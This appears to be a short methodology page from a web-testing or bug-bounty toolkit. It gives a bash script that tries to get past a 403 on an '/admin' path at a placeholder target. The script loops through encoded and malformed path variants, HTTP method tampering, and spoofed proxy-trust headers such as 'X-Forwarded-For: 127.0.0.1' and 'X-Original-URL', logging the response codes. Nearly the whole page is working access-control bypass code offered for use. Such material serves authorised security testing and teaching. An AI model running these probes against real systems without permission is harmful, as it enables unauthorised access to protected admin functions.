# 403-bypass — Examples

Protected path: `https://app.target.com/admin` (403 as low-priv).

```bash
D=target.com
OUT=outputs/vulns/$D
P=https://app.$D/admin

# baseline
curl -s -o /dev/null -w 'baseline: %{http_code}\n' -b 'session=you' "$P"

# path variants
for v in "/admin/" "/admin." "/AdMiN" "/%61dmin" "//admin" "/admin/./" "/admin/../admin" "/admin%00" ";/admin"; do
  code=$(curl -s -o /dev/null -w '%{http_code}' -b 'session=you' "https://app.$D$v")
  echo "$v -> $code"
done | tee $OUT/403-variants.txt

# method tampering
for m in GET HEAD OPTIONS POST PUT; do
  code=$(curl -s -o /dev/null -w '%{http_code}' -b 'session=you' -X $m "$P")
  echo "$m -> $code"
done

# proxy-trust headers
for h in 'X-Forwarded-For: 127.0.0.1' 'X-Real-IP: 127.0.0.1' 'X-Original-URL: /admin' 'True-Client-IP: 127.0.0.1' 'Forwarded: for=127.0.0.1'; do
  code=$(curl -s -o /dev/null -w '%{http_code}' -b 'session=you' -H "$h" "https://app.$D/")
  echo "$h -> $code"
done
```

Confirm any 200 with content by hand; log leads to `403-bypass-leads.json` + `notes/`.
